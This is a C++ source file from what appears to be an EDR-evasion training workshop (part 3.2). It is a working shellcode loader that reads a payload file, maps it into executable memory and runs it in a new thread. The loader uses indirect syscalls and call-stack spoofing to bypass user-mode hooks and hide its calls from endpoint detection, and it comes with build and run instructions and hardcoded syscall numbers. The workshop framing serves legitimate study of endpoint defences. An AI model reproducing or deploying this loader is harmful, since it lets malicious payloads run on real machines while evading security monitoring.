// ===========================================================================
// 3.2  Stack Spoofing + Indirect Syscalls
//      EDR Evasion Techniques Workshop — Part 3 (Loader: Stack Spoofing), 3.2
//      Educational / authorized lab use only.
//
// Adds indirect syscalls on top of 3.1. Instead of calling
// kernelbase!VirtualAlloc / kernelbase!VirtualProtect (hooked, and kernelbase
// frames stick out on the stack), the NT services are executed by hand-written
// stubs in asm/spoof.asm:
//     mov  r10, rcx           ; NT convention: r10 = first argument
//     mov  eax, <SSN>         ; build-specific syscall number
//     mov  r11, [rsp+XXh]     ; last argument slot = "syscall; ret" gadget
//     jmp  r11                ; -> syscall inside ntdll
//
// Effect (PDF 3.2.1): kernelbase disappears from the stack entirely,
// user-mode hooks are bypassed, and combined with Patch() the Unbacked caller
// is spoofed as well — both indicators erased from the API call stack.
//
// SSN CAVEAT: 0x18 (NtAllocateVirtualMemory) / 0x50 (NtProtectVirtualMemory)
// are hardcoded for current Win10/11 builds. CheckStubSSNs() prints the SSNs
// read from YOUR ntdll and warns on mismatch — edit asm/spoof.asm if needed.
//
// DEBUG (PDF 3.2.3): bp ntdll!NtProtectVirtualMemory will NOT fire (the API is
// bypassed). Breakpoint the syscall gadget instead: bp ntdll+0x<RVA> — the RVA
// is printed at startup by FindGadgets (the PDF used ntdll!NpClose+0x12).
//
// BUILD:  ml64 /c asm\spoof.asm
//         cl /EHsc /W4 3_2_stackspoof_indirect_syscalls.cpp spoof.obj /Fe:3_2_stackspoof_indirect_syscalls.exe
// RUN:    3_2_stackspoof_indirect_syscalls.exe [calc.bin]
// ===========================================================================

#include "common.h"

int main(int argc, char* argv[]) {
    const char* pszPayloadPath = (argc > 1) ? argv[1] : "calc.bin";

    std::vector<BYTE> payload;
    if (!ReadPayload(pszPayloadPath, payload)) {
        return 1;
    }

    // ---- Step 0: gadgets + SSN sanity check ----
    SPOOF_CONTEXT ctx = {};
    if (!FindGadgets(&ctx) || !ctx.bReady) {
        return 1;
    }
    CheckStubSSNs();

    // ---- Step 1: NtAllocateVirtualMemory (RW) via spoofed indirect syscall --
    // 6 real arguments + the syscall gadget as the 7th slot (the stub reads
    // [rsp+0x38]). All "PVOID" casts are just the varargs transport.
    PVOID  execMem    = nullptr;
    SIZE_T sAllocSize = payload.size();
    std::cout << "[+] NtAllocateVirtualMemory (RW) via spoofed indirect syscall\n";
    UINT_PTR uStatus = Patch(reinterpret_cast<PVOID>(NtAllocateVirtualMemoryStub), 7,
                             ctx.pGadget,
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(-1)),        // hProcess = current
                             reinterpret_cast<PVOID>(&execMem),                         // *BaseAddress
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(0)),         // ZeroBits
                             reinterpret_cast<PVOID>(&sAllocSize),                      // *RegionSize
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(MEM_COMMIT | MEM_RESERVE)),
                             reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_READWRITE)),
                             ctx.pSyscallGadget);                                       // extra slot 7
    if (!NT_SUCCESS(static_cast<NTSTATUS>(uStatus))) {
        std::cerr << "[-] NtAllocateVirtualMemory failed: 0x" << std::hex
                  << uStatus << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] RW buffer at 0x" << std::hex
              << reinterpret_cast<UINT_PTR>(execMem) << std::dec << "\n";

    // ---- Step 2: copy payload ----
    memcpy(execMem, payload.data(), payload.size());

    // ---- Step 3: NtProtectVirtualMemory RW -> RX via spoofed indirect call --
    // 5 real arguments + the gadget as the 6th slot (the stub reads [rsp+0x30]).
    PVOID  pBase           = execMem;        // in/out: rounded to page base
    SIZE_T sRegionSize     = payload.size(); // in/out: rounded to page size
    DWORD  dwOldProtection = 0;
    std::cout << "[+] NtProtectVirtualMemory (RW -> RX) via spoofed indirect syscall\n";
    uStatus = Patch(reinterpret_cast<PVOID>(NtProtectVirtualMemoryStub), 6,
                    ctx.pGadget,
                    reinterpret_cast<PVOID>(static_cast<UINT_PTR>(-1)),        // hProcess = current
                    reinterpret_cast<PVOID>(&pBase),                           // *BaseAddress
                    reinterpret_cast<PVOID>(&sRegionSize),                     // *RegionSize
                    reinterpret_cast<PVOID>(static_cast<UINT_PTR>(PAGE_EXECUTE_READ)),  // NewProtect
                    reinterpret_cast<PVOID>(&dwOldProtection),                 // *OldProtect
                    ctx.pSyscallGadget);                                       // extra slot 6
    if (!NT_SUCCESS(static_cast<NTSTATUS>(uStatus))) {
        std::cerr << "[-] NtProtectVirtualMemory failed: 0x" << std::hex
                  << uStatus << std::dec << "\n";
        return 1;
    }
    std::cout << "[+] Protection now RX (old 0x" << std::hex << dwOldProtection
              << std::dec << ")\n";
    std::cout << "[i] kernelbase is gone from the stack; the caller shown is the "
              << "ntdll gadget\n";

    // ---- Step 4: execute (still unbacked — 3.3 fixes the origin) ----
    DWORD dwThreadId = 0;  // out-parameter: always pass a real address
    HANDLE hThread = CreateThread(nullptr, 0,
        reinterpret_cast<LPTHREAD_START_ROUTINE>(execMem), nullptr, 0, &dwThreadId);
    if (!hThread) {
        std::cerr << "[-] CreateThread failed: " << GetLastError() << "\n";
        return 1;
    }
    std::cout << "[+] Thread " << dwThreadId << " started (execution from unbacked "
              << "memory is expected here — 3.3 fixes that)\n";

    WaitForSingleObject(hThread, INFINITE);
    CloseHandle(hThread);

    std::cout << "[+] Done\n";
    return 0;
}
